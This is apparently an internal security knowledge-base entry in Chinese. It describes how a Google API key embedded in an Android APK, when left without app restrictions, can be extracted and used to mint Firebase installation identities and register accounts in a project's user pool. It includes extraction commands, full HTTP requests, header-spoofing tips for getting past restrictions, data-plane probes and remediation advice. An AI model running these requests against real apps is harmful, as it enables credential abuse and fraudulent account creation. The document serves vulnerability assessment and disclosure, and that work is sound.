# APK 内置 Google API Key 未配置限制 → 匿名签发 Firebase 安装身份 + 匿名写入项目用户池

> 本文 key / refreshToken / idToken / 邮箱口令均已脱敏。复现时按第 2 节从目标 APK 现场提取，不要向本文找原值。

## 0. 一句话结论

APK `resources.arsc` 里的 Google API Key 若**没配**「Android 应用」限制（包名 + 签名 SHA-1），
第三方零凭据即可调用 Firebase 客户端面：

1. `POST firebaseinstallations .../installations` → 返回 `fid` + `refreshToken` + 7 天 ES256 JWT
   （payload 带 `projectNumber`），且 `authTokens:generate` 可无限续期 ⇒ **项目级安装身份可无限量匿名制造**；
2. 若项目已启用 Firebase Auth（Identity Toolkit），`POST /v1/accounts:signUp` → **任意邮箱匿名注册进该项目用户池**，
   返回 `iss=https://securetoken.google.com/<PROJECT_ID>`、`aud=<PROJECT_ID>`、`email_verified=false` 的 idToken
   ⇒ 任何以该项目为身份源/受众的后端，都可能被这种自造身份穿过。

**边界**：这只是「项目客户端凭据可被滥用 + 身份体系可被匿名写入」，**不等于**读到用户数据。
是否升级为 high 取决于第 4 节的数据面探针结果。

## 1. 前置条件

- 目标官方 APK（无需脱壳，能读到资源表字符串即可）。
- 出网可达 `*.googleapis.com`；零 Google 账号、零 Cookie、零 OAuth token、零 Referer。
- **本形态不需要** `aapt dump badging`、不需要解析 APK Signing Block 取 SHA-1 —— 那是「key 配了 Android 限制」时的另一条路径（KB 516）。

## 2. 从 APK 取配置（零成本）

```bash
python - <<'EOF'
import re
b = open('app.apk','rb').read()
print(set(re.findall(rb'AIza[0-9A-Za-z_\-]{35}', b)))
EOF
# 或
strings -a app.apk | grep -Eo '(AIza[0-9A-Za-z_-]{35}|1:[0-9]{12,13}:android:[0-9a-f]{16,24}|[a-z0-9-]+\.firebasestorage\.app|[a-z0-9-]+\.appspot\.com)' | sort -u
```

需要落出的字段：

| 字段 | 形态 | 用途 |
|---|---|---|
| `google_api_key` | `AIza[0-9A-Za-z_-]{35}` | 请求里的 `?key=` |
| `project_number` | 12–13 位数字 | Installations 路径 `/v1/projects/<num>` |
| `project_id` | 如 `<org>-278dd` | Firestore/RTDB/Hosting 路径、token 的 aud |
| `mobilesdk_app_id` | `1:<num>:android:<20 位 hex>` | `appId`（本形态可用真实值，也可用全 0） |
| `storage_bucket` | `<project>.firebasestorage.app` / `.appspot.com` | Storage 探针 |

## 3. 复现

### 3.1 确认 key 有效 + 项目归属（只读，无副作用）

```http
GET /identitytoolkit/v3/relyingparty/getProjectConfig?key=<KEY> HTTP/1.1
Host: www.googleapis.com
```

实测 200：`{"projectId":"<PROJECT_NUMBER>","authorizedDomains":["localhost","<PROJECT_ID>.firebaseapp.com","<PROJECT_ID>.web.app"]}`

判读：200 ⇒ key 有效且归属该项目；`400 API_KEY_INVALID` ⇒ key 已轮换，结束。

### 3.2 判是否有应用限制（核心证据）

```http
POST /v1/projects/<PROJECT_NUMBER>/installations?key=<KEY> HTTP/1.1
Host: firebaseinstallations.googleapis.com
Content-Type: application/json

{"appId":"1:<PROJECT_NUMBER>:android:<APP_ID_SUFFIX>","authVersion":"FIS_v2","fid":"<一次性8-16字符>","sdkVersion":"a:17.0.0"}
```

实测 200：

```json
{"name":"projects/<NUM>/installations/<FID>","fid":"<FID>",
 "refreshToken":"<REDACTED>",
 "authToken":{"token":"<JWT alg=ES256, payload.projectNumber=<NUM>>","expiresIn":"604800s"}}
```

**两态对照（必做，否则会把「没绑」误判成「绑了但被绕过」）**：
同一请求补 `X-Android-Package: <包名>` + `X-Android-Cert: 00..0`（SHA-1 大写无冒号）再打一发，
仍 200 且返回**不同的 fid** ⇒ 限制类型不是 Android 应用绑定，而是根本没配。

判读表：

| 返回 | 含义 |
|---|---|
| 200 + fid | key 无应用限制，链路通，本形态成立 |
| `403 API_KEY_ANDROID_APP_BLOCKED`（`metadata.androidPackage="<empty>"`） | 配了 Android 绑定 → 转 KB 516 取包名 + SHA-1 补头 |
| `403 API_KEY_HTTP_REFERRER_BLOCKED` | 配了来源限制 → 补 `Referer: https://<PROJECT_ID>.firebaseapp.com/` 复测 |
| `400 API_KEY_INVALID` | key 已废 |

续期（把「一次 200」升级为「可持续身份」）：

```http
POST /v1/projects/<NUM>/installations/<FID>/authTokens:generate?key=<KEY>
Authorization: FIS_v2 <refreshToken>
Content-Type: application/json

{}
```

200 → 新 7 天 token。`installations` 与 `authTokens:generate` 都是写操作，生产目标每次用一次性 fid，禁止循环/批量。

### 3.3 项目启用 Auth 时：匿名写入用户池（本形态的高价值分支）

```http
POST /v1/accounts:signUp?key=<KEY> HTTP/1.1
Host: identitytoolkit.googleapis.com
Content-Type: application/json

{"email":"<自控邮箱>","password":"<32+ 位随机>","returnSecureToken":true}
```

实测 200：

```json
{"kind":"identitytoolkit#SignupNewUserResponse","idToken":"<JWT>","refreshToken":"<REDACTED>","expiresIn":"3600"}
```

解 idToken payload：`iss=https://securetoken.google.com/<PROJECT_ID>`、`aud=<PROJECT_ID>`、
`user_id=<UID>`、`email_verified=false`。

结论口径：
- 200 ⇒ 项目开放邮箱注册，匿名者可在目标项目用户池里持续造号（账号池污染、风控/频控绕过、后续撞库/诈骗账号准备）；
- 该 idToken 的受众是**项目 ID**。若某后端用 `GoogleIdTokenVerifier` 且以 `aud=<PROJECT_ID>` 校验，则可被直接穿过；
  若后端以 Android/Web OAuth client_id 为受众，则永远不匹配，此 token 无效（此时唯一出路是 Firebase Admin SDK 服务账号私钥）。
- `400 CONFIGURATION_NOT_FOUND` ⇒ 项目未启用 Auth，跳到第 4 节做数据面探针。

**路径坑**：`/v1/projects/<PROJECT_ID>/accounts:signUp` 会 404，必须用不带 `projects` 的 `/v1/accounts:signUp`。
**操作红线**：每个目标只验 1 个探针账号，不批量、不撞真实用户邮箱。

### 3.4 数据面边界探针（决定 low / medium / high）

| 面 | 请求 | 阴性表现（= 无数据面） | 阳性含义 |
|---|---|---|---|
| Firestore | `GET firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<coll>?pageSize=3&key=<KEY>` | `403 {"reason":"SERVICE_DISABLED","message":"Cloud Firestore API has not been used in project ..."}` | 服务已开通 → 进 rules 审计 |
| Firebase Storage | `GET firebasestorage.googleapis.com/v0/b/<bucket>/o?maxResults=5&key=<KEY>` | `404 {"error":{"code":404,"message":"Not Found."}}` | 桶存在 → 判 rules |
| RTDB | `GET <PROJECT_ID>-default-rtdb.firebaseio.com/.json?shallow=true` 与 `<region>.firebasedatabase.app/...` | `404 {"error":"404 Not Found"}` | 200 JSON ⇒ 直接读库 |
| GCS | `GET storage.googleapis.com/<bucket>/` | `<Code>NoSuchBucket</Code>` | 桶存在 |
| Hosting | `GET <PROJECT_ID>.web.app/` 与 `/__/firebase/init.json` | `404 Site Not Found` | 站点存在，继续找静态泄露 |
| Gemini / YouTube | `GET generativelanguage.googleapis.com/v1beta/models?key=` / `youtube/v3/search?...&key=` | `403 API_KEY_SERVICE_BLOCKED` | 不在 key 白名单 |
| Cloud Functions / Remote Config / Firebase Management | 项目级路径 + key | `401 CREDENTIALS_MISSING`（「API keys are not supported by this API」） | 只认 OAuth，key 永远不可用，**别当成 key 失效** |
| Vision / TTS / Drive | 对应 v1 路径 | `403 SERVICE_DISABLED`（报错带 project 号） | 在 key 白名单内但项目未开通 |
| Maps Geocoding | `maps.googleapis.com/maps/api/geocode/json?...&key=` | HTTP 200 但 `status=REQUEST_DENIED` | 看 body 不看状态码 |

## 4. 判据与误判清单

| 返回 | 含义 | 结论 |
|---|---|---|
| installations 200（无 Android 头） | key 无应用限制 | **漏洞成立（凭据滥用）** |
| installations 200 且全 0 appId 也被签发 | 服务端不校验 appId 归属 | 证据加强 |
| signUp 200 + aud=<PROJECT_ID> | 项目开放匿名邮箱注册 | **身份面写入成立** |
| signUp `CONFIGURATION_NOT_FOUND` | 项目未启用 Auth | 该面不可用，不是 key 失效 |
| `SERVICE_DISABLED` / `API has not been used in project` | 服务未开通 | 换集合/换桶无意义 |
| Storage / RTDB `404 Not Found` | 桶/库不存在 | 该面不存在 |
| `API keys are not supported by this API` | 协议层只收 OAuth2 | 非配置问题 |
| `API_KEY_SERVICE_BLOCKED` | key 的 API 限制白名单生效 | 排除该服务 |
| Remote Config 200 + `{"state":"NO_TEMPLATE"}` | key 有效、未受限，项目无模板 | 形态判定成功，不是失败 |

常见误判：
1. 看到 `NO_TEMPLATE` 以为 key 无效 —— 200 才是关键，body 是业务内容。
2. 以为必须用 APK 里的真实 appId —— 全 0 也签发，说明服务端不校验归属；若全 0 被拒而真实 appId 通过，说明走的是「限制绕过」路径（516）。
3. 把 `SERVICE_DISABLED` 当 Firestore rules 拒绝 —— 服务没开通，换集合无用。
4. 把 signUp 200 直接写成「可读全部用户数据」—— 必须跑完第 3.4 节；但也别反向写成「无影响」，匿名写入用户池本身即风险。
5. 反复 POST installations 做测试 —— 污染项目安装记录并可能触发配额，用一次性 fid。
6. 代理/中间人环境 —— `curl --noproxy '*'`、`requests(trust_env=False, verify=False)`，否则可能拿到代理页被误判成 200/404。
7. PowerShell 5.1 把 JSON 传给 `curl.exe` 会被剥引号（回 `400 parseError`）—— 体落盘后 `--data-binary @body.json`。

## 5. 修复建议

- GCP Console 给该 key 补「Android 应用限制」（包名 + 签名 SHA-1）并收紧「API 限制」白名单到业务实际调用的 API；
- 关闭不需要的「匿名邮箱/密码注册」或加 App Check；
- 敏感配置改服务端下发，不在 APK 里放可复用的客户端凭据；
- 轮换 key 并清理异常 installation / 用户记录。

## 6. 溯源与关联

- 实测：2026-11-10，Windows 执行机（PowerShell 5.1 + curl.exe 8.x，`--noproxy '*'` 直连 `*.googleapis.com`），
  输入为某交易所 Android APK（199,185,290 B，`resources.arsc` 内明文 AIza 串），零 Cookie / 零 OAuth / 零 Google 账号。
- 同一目标的阴性边界单独记于 KB 1047；「key 配了 Android 限制」时的绕过路径见 KB 516；
  同类形态在另一目标的完整实测（含 Remote Config 面）见 KB 1072。